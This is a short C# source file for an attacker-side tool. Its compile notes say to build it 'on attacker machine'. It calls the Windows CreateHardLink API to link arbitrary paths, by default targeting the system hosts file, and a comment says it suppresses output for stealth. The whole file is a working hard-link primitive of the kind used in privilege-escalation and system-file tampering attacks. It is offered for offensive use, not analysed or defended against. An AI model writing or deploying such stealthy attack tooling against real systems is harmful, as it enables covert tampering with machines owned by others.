// hardlink.cs
// Compile on attacker machine:
//   Windows: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /target:exe /platform:x64 /optimize /out:hardlink.exe hardlink.cs
//   Linux:   mcs -target:exe -out:hardlink.exe hardlink.cs

using System;
using System.Runtime.InteropServices;

namespace Hardlink
{
    class Program
    {
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern bool CreateHardLink(
            string lpFileName,
            string lpExistingFileName,
            IntPtr lpSecurityAttributes
        );

        static void Main(string[] args)
        {
            // Default paths - can be modified
            string target = @"C:\Windows\System32\drivers\etc\hosts2";
            string source = @"C:\Windows\System32\drivers\etc\hosts";

            // Allow command line override
            if (args.Length >= 2)
            {
                target = args[0];
                source = args[1];
            }

            try
            {
                bool result = CreateHardLink(target, source, IntPtr.Zero);

                if (result)
                {
                    // Silent success - no output for stealth
                    Environment.ExitCode = 0;
                }
                else
                {
                    int error = Marshal.GetLastWin32Error();
                    Environment.ExitCode = error;
                }
            }
            catch
            {
                Environment.ExitCode = -1;
            }
        }
    }
}
